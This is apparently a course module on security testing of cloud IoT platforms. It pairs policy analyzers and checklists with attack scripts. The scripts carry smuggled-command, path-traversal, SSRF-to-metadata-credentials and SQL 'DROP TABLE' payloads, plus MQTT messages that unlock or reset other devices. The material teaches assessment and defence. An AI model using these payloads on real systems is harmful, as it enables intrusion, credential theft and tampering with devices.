# Cloud IoT Platform Security Testing

## Learning Objectives
- Understand cloud IoT platform architectures (AWS IoT, Azure IoT, Google Cloud IoT)
- Test cloud-side APIs, device provisioning, and data pipelines
- Exploit misconfigured cloud storage, functions, and permissions
- Attack device-to-cloud communication channels
- Assess IoT platform security posture comprehensively

## 1. Cloud IoT Architecture

### 1.1 Major IoT Cloud Platforms
```
Cloud IoT Platform Architecture:
┌─────────────────────────────────────────────────────────┐
│                    Cloud IoT Platform                    │
│                                                          │
│  ┌──────────┐  ┌──────────┐  ┌──────────┐  ┌────────┐ │
│  │ Device   │  │ Message  │  │ Rules    │  │ Data   │ │
│  │ Registry │  │ Broker   │  │ Engine   │  │ Store  │ │
│  └────┬─────┘  └────┬─────┘  └────┬─────┘  └───┬────┘ │
│       │              │              │             │      │
│  ┌────┴─────┐  ┌────┴─────┐  ┌────┴─────┐  ┌───┴────┐ │
│  │ Identity │  │ Shadow/  │  │ Lambda/  │  │ Time   │ │
│  │ Service  │  │ Twin     │  │ Functions│  │ Series │ │
│  └──────────┘  └──────────┘  └──────────┘  └────────┘ │
│                                                          │
│  Platform Examples:                                      │
│  - AWS IoT Core (MQTT, HTTP, WebSocket)                 │
│  - Azure IoT Hub (AMQP, MQTT, HTTP)                    │
│  - Google Cloud IoT Core (MQTT, HTTP)                   │
│  - ThingsBoard, EMQ X, HiveMQ (self-hosted)            │
└─────────────────────────────────────────────────────────┘
```

### 1.2 Attack Surface Mapping
```
Cloud IoT Attack Surface:

1. Device Provisioning
   ├── Certificate/key generation
   ├── Device registration APIs
   ├── Bulk provisioning endpoints
   └── Just-in-time provisioning

2. Communication Channels
   ├── MQTT broker (8883/TLS, 1883/plain)
   ├── HTTP/REST API endpoints
   ├── WebSocket connections
   └── AMQP message queues

3. Cloud Services
   ├── S3/Blob storage (firmware, logs, configs)
   ├── Lambda/Functions (data processing)
   ├── Database (DynamoDB, CosmosDB, BigQuery)
   ├── API Gateway
   └── IAM/RBAC policies

4. Management Plane
   ├── Admin console/dashboard
   ├── Device management APIs
   ├── OTA update service
   └── Fleet management
```

## 2. AWS IoT Security Testing

### 2.1 AWS IoT Enumeration
```bash
# Prerequisites: AWS CLI with credentials
pip install awscli boto3

# List IoT things (devices)
aws iot list-things --region us-east-1
aws iot describe-thing --thing-name "smart-sensor-001"

# List IoT policies
aws iot list-policies
aws iot get-policy --policy-name "IoTDevicePolicy"

# List certificates
aws iot list-certificates
aws iot describe-certificate --certificate-id "CERT_ID"

# List IoT endpoints
aws iot describe-endpoint --endpoint-type iot:Data-ATS

# Check MQTT topics
aws iot list-topic-rules
aws iot get-topic-rule --rule-name "ProcessSensorData"

# Check device shadows (digital twins)
aws iot-data get-thing-shadow --thing-name "smart-sensor-001" /tmp/shadow.json
cat /tmp/shadow.json | python3 -m json.tool

# List IoT jobs (OTA updates, commands)
aws iot list-jobs
aws iot describe-job --job-id "JOB_ID"
```

### 2.2 AWS IoT Policy Analysis
```python
#!/usr/bin/env python3
"""Analyze AWS IoT policies for over-permissive configurations"""

import boto3
import json

class AWSIoTPolicyAnalyzer:
    def __init__(self, region='us-east-1'):
        self.iot = boto3.client('iot', region_name=region)
        self.findings = []

    def analyze_all_policies(self):
        """Check all IoT policies for security issues"""
        policies = self.iot.list_policies()['policies']

        for policy in policies:
            name = policy['policyName']
            doc = self.iot.get_policy(policyName=name)
            policy_doc = json.loads(doc['policyDocument'])

            print(f"\n[*] Analyzing policy: {name}")
            self._check_policy(name, policy_doc)

        return self.findings

    def _check_policy(self, name, policy_doc):
        for statement in policy_doc.get('Statement', []):
            effect = statement.get('Effect', '')
            action = statement.get('Action', '')
            resource = statement.get('Resource', '')

            # Check for wildcard permissions
            if action == 'iot:*' or (isinstance(action, list) and 'iot:*' in action):
                self.findings.append({
                    "policy": name,
                    "severity": "CRITICAL",
                    "issue": "Wildcard IoT actions (iot:*)",
                    "detail": "Device can perform ANY IoT action"
                })

            if resource == '*':
                self.findings.append({
                    "policy": name,
                    "severity": "HIGH",
                    "issue": "Wildcard resource",
                    "detail": "Policy applies to ALL resources"
                })

            # Check for overly broad MQTT permissions
            if isinstance(action, list):
                actions = action
            else:
                actions = [action]

            for a in actions:
                if 'Subscribe' in str(a) and resource == '*':
                    self.findings.append({
                        "policy": name,
                        "severity": "HIGH",
                        "issue": "Can subscribe to any MQTT topic",
                        "detail": "Device can eavesdrop on all topics including other devices"
                    })

                if 'Publish' in str(a) and resource == '*':
                    self.findings.append({
                        "policy": name,
                        "severity": "HIGH",
                        "issue": "Can publish to any MQTT topic",
                        "detail": "Device can send commands to other devices"
                    })

            # Check for dangerous actions
            dangerous = ['iot:CreateThing', 'iot:DeleteThing', 'iot:UpdateThingShadow',
                         'iot:CreatePolicy', 'iot:AttachPolicy', 'iot:CreateKeysAndCertificate']
            for a in actions:
                if a in dangerous:
                    self.findings.append({
                        "policy": name,
                        "severity": "MEDIUM",
                        "issue": f"Dangerous action allowed: {a}",
                        "detail": "Device can modify IoT infrastructure"
                    })

        for f in self.findings:
            print(f"  [{f['severity']}] {f['issue']}: {f['detail']}")

analyzer = AWSIoTPolicyAnalyzer()
findings = analyzer.analyze_all_policies()
```

### 2.3 MQTT Topic Exploitation on AWS IoT
```python
#!/usr/bin/env python3
"""Test MQTT topic permissions on AWS IoT Core"""

import ssl
import paho.mqtt.client as mqtt
import json
import time

class AWSIoTMQTTTester:
    def __init__(self, endpoint, cert_path, key_path, ca_path):
        self.endpoint = endpoint
        self.client = mqtt.Client()
        self.client.tls_set(
            ca_certs=ca_path,
            certfile=cert_path,
            keyfile=key_path,
            tls_version=ssl.PROTOCOL_TLSv1_2
        )
        self.client.on_connect = self._on_connect
        self.client.on_message = self._on_message
        self.received = []

    def _on_connect(self, client, userdata, flags, rc):
        print(f"[*] Connected with result code: {rc}")

    def _on_message(self, client, userdata, msg):
        print(f"[MSG] {msg.topic}: {msg.payload.decode()}")
        self.received.append({"topic": msg.topic, "payload": msg.payload.decode()})

    def test_topic_permissions(self):
        """Test what topics we can subscribe to and publish on"""
        self.client.connect(self.endpoint, 8883)
        self.client.loop_start()
        time.sleep(2)

        # Test wildcard subscription (should be blocked for devices)
        test_subs = [
            "#",                          # All topics
            "$aws/things/+/shadow/update", # All device shadows
            "+/sensors/#",                 # All sensor data
            "$aws/things/+/jobs/#",        # All device jobs
            "$SYS/#",                      # System topics
        ]

        for topic in test_subs:
            result = self.client.subscribe(topic, qos=1)
            print(f"[SUB] {topic}: {'OK' if result[0] == 0 else 'FAILED'}")

        time.sleep(5)

        # Test publish to other devices
        test_pubs = [
            ("other-device/commands", '{"action":"reboot"}'),
            ("$aws/things/other-device/shadow/update", '{"state":{"desired":{"locked":false}}}'),
            ("admin/alerts", '{"alert":"test"}'),
        ]

        for topic, payload in test_pubs:
            result = self.client.publish(topic, payload, qos=1)
            print(f"[PUB] {topic}: {'OK' if result.rc == 0 else 'FAILED'}")

        time.sleep(5)
        self.client.loop_stop()
        return self.received

tester = AWSIoTMQTTTester(
    endpoint="xxxxx.iot.us-east-1.amazonaws.com",
    cert_path="device-cert.pem",
    key_path="device-key.pem",
    ca_path="AmazonRootCA1.pem"
)
tester.test_topic_permissions()
```

## 3. Azure IoT Hub Security Testing

### 3.1 Azure IoT Enumeration
```bash
# Azure CLI IoT extension
az extension add --name azure-iot

# List IoT Hubs
az iot hub list

# List devices in hub
az iot hub device-identity list --hub-name MyIoTHub

# Get device details
az iot hub device-identity show --hub-name MyIoTHub --device-id "device001"

# Get device connection string
az iot hub device-identity connection-string show --hub-name MyIoTHub --device-id "device001"

# Monitor device-to-cloud messages
az iot hub monitor-events --hub-name MyIoTHub --device-id "device001"

# Get device twin
az iot hub device-twin show --hub-name MyIoTHub --device-id "device001"

# Check shared access policies
az iot hub policy list --hub-name MyIoTHub
az iot hub policy show --hub-name MyIoTHub --name "iothubowner"
```

### 3.2 Azure IoT Security Checks
```python
#!/usr/bin/env python3
"""Security assessment for Azure IoT Hub"""

from azure.iot.hub import IoTHubRegistryManager
from azure.iot.hub.models import Twin
import json

class AzureIoTAssessor:
    def __init__(self, connection_string):
        self.registry = IoTHubRegistryManager(connection_string)
        self.findings = []

    def assess_devices(self):
        """Check all devices for security issues"""
        devices = self.registry.get_devices()

        for device in devices:
            print(f"\n[*] Checking device: {device.device_id}")

            # Check authentication type
            auth = device.authentication
            if auth.type == "sas":
                # SAS tokens can be weaker than X.509
                self.findings.append({
                    "device": device.device_id,
                    "severity": "MEDIUM",
                    "issue": "Using SAS token authentication (X.509 recommended)"
                })

                # Check for symmetric key (shared key auth)
                if auth.symmetric_key and auth.symmetric_key.primary_key:
                    self.findings.append({
                        "device": device.device_id,
                        "severity": "INFO",
                        "issue": "Symmetric key authentication in use"
                    })

            # Check connection state
            if device.connection_state == "Connected":
                print(f"  Device is currently connected")

            # Check device twin for sensitive data
            twin = self.registry.get_twin(device.device_id)
            twin_str = json.dumps(twin.as_dict())

            sensitive_patterns = ["password", "secret", "key", "token", "credential"]
            for pattern in sensitive_patterns:
                if pattern in twin_str.lower():
                    self.findings.append({
                        "device": device.device_id,
                        "severity": "HIGH",
                        "issue": f"Sensitive data in device twin: '{pattern}' found"
                    })

        return self.findings

# Usage
assessor = AzureIoTAssessor("HostName=myhub.azure-devices.net;SharedAccessKeyName=iothubowner;SharedAccessKey=xxx")
findings = assessor.assess_devices()
for f in findings:
    print(f"[{f['severity']}] {f['device']}: {f['issue']}")
```

## 4. Cloud Storage & Misconfiguration

### 4.1 S3 Bucket Discovery for IoT
```bash
# IoT vendors often use S3 for firmware, logs, and configs
# Common naming patterns
for prefix in firmware update ota config device iot smart; do
  for vendor in vendorname brandname; do
    bucket="${vendor}-${prefix}"
    aws s3 ls "s3://${bucket}" 2>/dev/null && echo "[OPEN] $bucket"
  done
done

# Check for public firmware buckets
aws s3 ls s3://vendor-firmware --no-sign-request 2>/dev/null

# Download exposed firmware
aws s3 cp s3://vendor-firmware/latest.bin ./firmware.bin --no-sign-request

# Check for exposed device logs
aws s3 ls s3://vendor-iot-logs/ --no-sign-request --recursive

# Look for device certificates in buckets
aws s3 ls s3://vendor-devices/ --no-sign-request --recursive | grep -E "\.pem|\.crt|\.key"

# GCP bucket check
gsutil ls gs://vendor-iot-data/

# Azure blob check
az storage blob list --container-name iot-devices --account-name vendorstorage --auth-mode anonymous
```

### 4.2 Serverless Function Exploitation
```python
#!/usr/bin/env python3
"""Test IoT cloud serverless functions for vulnerabilities"""

import requests
import json

class IoTLambdaTester:
    """
    IoT platforms often use Lambda/Functions for:
    - Processing device telemetry
    - OTA update management
    - Alert/notification handling
    - Device provisioning
    """

    def __init__(self, api_gateway_url):
        self.base_url = api_gateway_url

    def test_injection(self):
        """Test for injection in Lambda processing"""
        payloads = [
            # NoSQL injection (DynamoDB)
            {"device_id": {"$gt": ""}, "action": "get_config"},
            # Command injection (if Lambda shells out)
            {"device_id": "device001; cat /etc/passwd", "action": "diagnose"},
            # Path traversal
            {"firmware_path": "../../../etc/passwd"},
            # SSRF via Lambda
            {"callback_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
            # Event injection
            {"topic": "admin/commands", "payload": '{"action":"factory_reset","target":"*"}'},
        ]

        for payload in payloads:
            try:
                r = requests.post(f"{self.base_url}/device/action",
                                 json=payload, timeout=10)
                print(f"[*] Payload: {json.dumps(payload)[:80]}")
                print(f"    Status: {r.status_code}")
                if r.status_code == 200:
                    print(f"    Response: {r.text[:200]}")
            except Exception as e:
                print(f"    Error: {e}")

    def test_event_manipulation(self):
        """Send crafted IoT events to trigger unexpected behavior"""
        events = [
            # Oversized payload
            {"data": "A" * 1000000, "device_id": "test"},
            # Negative sensor values
            {"temperature": -999999, "device_id": "sensor001"},
            # Future timestamp
            {"timestamp": 9999999999, "device_id": "sensor001"},
            # SQL in telemetry
            {"temperature": "22; DROP TABLE devices;--", "device_id": "sensor001"},
        ]
        for event in events:
            r = requests.post(f"{self.base_url}/telemetry", json=event, timeout=10)
            print(f"[*] Event response: {r.status_code} - {r.text[:100]}")

tester = IoTLambdaTester("https://api.iot-vendor.com")
tester.test_injection()
tester.test_event_manipulation()
```

## 5. OTA Update Security

### 5.1 OTA Update Attack Vectors
```bash
# OTA (Over-the-Air) update systems are critical attack surfaces

# 1. Intercept firmware update URL
# Monitor MQTT shadow/twin for update commands
mosquitto_sub -h broker.iot-vendor.com -t '$aws/things/+/jobs/#' -u device -P pass

# 2. Check for unsigned firmware
curl -s "https://ota.iot-vendor.com/firmware/latest" -o firmware.bin
binwalk firmware.bin
# If no signature verification, we can push malicious firmware

# 3. Test for downgrade attacks
curl -X POST "https://api.iot-vendor.com/devices/001/update" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"firmware_version": "1.0.0"}'  # Old vulnerable version

# 4. MITM the update channel
# If firmware is downloaded over HTTP (not HTTPS)
# or if certificate validation is weak
mitmproxy --mode transparent -s modify_firmware.py

# 5. Tamper with update manifest
# Many systems use a JSON manifest listing firmware URL + hash
# If the manifest isn't signed, we can redirect to malicious firmware
```

### 5.2 Secure OTA Assessment Checklist
```
OTA Update Security Checklist:
1. [ ] Is firmware signed with strong cryptography (RSA-2048+, ECDSA)?
2. [ ] Is the signing key properly protected (HSM, secure enclave)?
3. [ ] Does the device verify firmware signature BEFORE installing?
4. [ ] Is the update channel encrypted (TLS 1.2+)?
5. [ ] Does the device validate the server certificate?
6. [ ] Are firmware version downgrades prevented?
7. [ ] Is the update manifest/metadata also signed?
8. [ ] Is there rollback protection (anti-rollback counter)?
9. [ ] Are partial/interrupted updates handled safely?
10. [ ] Is the update process atomic (no bricking on failure)?
11. [ ] Are delta updates verified independently?
12. [ ] Is the update server authenticated by the device?
```

## 6. IoT Data Pipeline Security

### 6.1 Data Flow Analysis
```python
#!/usr/bin/env python3
"""Analyze IoT data pipeline for security issues"""

class IoTDataPipelineAssessor:
    """
    IoT data flows:
    Device -> MQTT/HTTP -> Message Broker -> Rules Engine -> 
    -> Storage (S3/DB) -> Analytics -> Dashboard

    Each stage has potential vulnerabilities:
    - Data injection at ingestion
    - Insufficient access controls on storage
    - Sensitive data in logs/analytics
    - Cross-tenant data leakage
    """

    def __init__(self):
        self.findings = []

    def check_data_encryption(self):
        """Verify data encryption at rest and in transit"""
        checks = {
            "MQTT TLS": "Is MQTT using TLS 1.2+ (port 8883 vs 1883)?",
            "HTTP TLS": "Are REST APIs using HTTPS exclusively?",
            "Storage encryption": "Is stored telemetry encrypted (S3 SSE, DB TDE)?",
            "Key management": "Are encryption keys rotated regularly?",
            "PII handling": "Is personally identifiable information encrypted separately?",
        }
        for check, question in checks.items():
            print(f"  [ ] {check}: {question}")

    def check_data_isolation(self):
        """Verify multi-tenant data isolation"""
        tests = [
            "Can Device A read Device B's data?",
            "Can Tenant A's API key access Tenant B's devices?",
            "Are database queries properly scoped to tenant?",
            "Is there row-level security on shared tables?",
            "Can analytics dashboards leak cross-tenant data?",
        ]
        for test in tests:
            print(f"  [ ] {test}")

    def check_data_retention(self):
        """Verify proper data lifecycle management"""
        checks = [
            "Is there a data retention policy?",
            "Are old device logs automatically purged?",
            "Can users request data deletion (GDPR)?",
            "Are backups encrypted and access-controlled?",
            "Is sensitive telemetry anonymized for analytics?",
        ]
        for check in checks:
            print(f"  [ ] {check}")

assessor = IoTDataPipelineAssessor()
print("\n=== Data Encryption ===")
assessor.check_data_encryption()
print("\n=== Data Isolation ===")
assessor.check_data_isolation()
print("\n=== Data Retention ===")
assessor.check_data_retention()
```

## 7. Hands-On Lab: Cloud IoT Security Assessment

### Lab Setup
```bash
# Deploy local IoT cloud stack
# Option 1: ThingsBoard (open-source IoT platform)
docker run -it -p 9090:9090 -p 1883:1883 -p 5683:5683 \
  -v ~/.mytb-data:/data -v ~/.mytb-logs:/var/log/thingsboard \
  --name thingsboard --restart always thingsboard/tb-postgres

# Option 2: AWS IoT local (Greengrass)
docker run --rm -it -p 8883:8883 amazon/aws-iot-greengrass:latest

# Option 3: Eclipse Mosquitto + Node-RED
docker-compose up -d  # with mosquitto + nodered + influxdb + grafana

# Register test devices and generate credentials
# Access ThingsBoard at http://localhost:9090
# Default: tenant@thingsboard.org / tenant
```

### Exercise Checklist
1. Map the complete cloud IoT architecture
2. Enumerate all devices, policies, and certificates
3. Analyze IoT policies for over-permissive rules
4. Test MQTT topic isolation between devices
5. Check for exposed cloud storage (S3, Blob, GCS)
6. Test OTA update mechanism for signature verification
7. Assess data pipeline for injection and leakage
8. Test serverless functions for injection attacks
9. Verify data encryption at rest and in transit
10. Document all findings with severity ratings

## Summary
- Cloud IoT platforms add significant attack surface beyond the device
- AWS IoT policies often grant excessive permissions (wildcard topics)
- MQTT topic isolation is critical but frequently misconfigured
- Cloud storage misconfigurations expose firmware and device data
- OTA updates must be cryptographically signed and verified
- Multi-tenant data isolation failures cause cross-device attacks
- Serverless functions processing IoT data are vulnerable to injection
- Complete cloud security assessment requires checking all three layers: device, communication, cloud

---
*Next Module: [Reverse Engineering](../09-reverse-engineering/arm-reversing.md)*
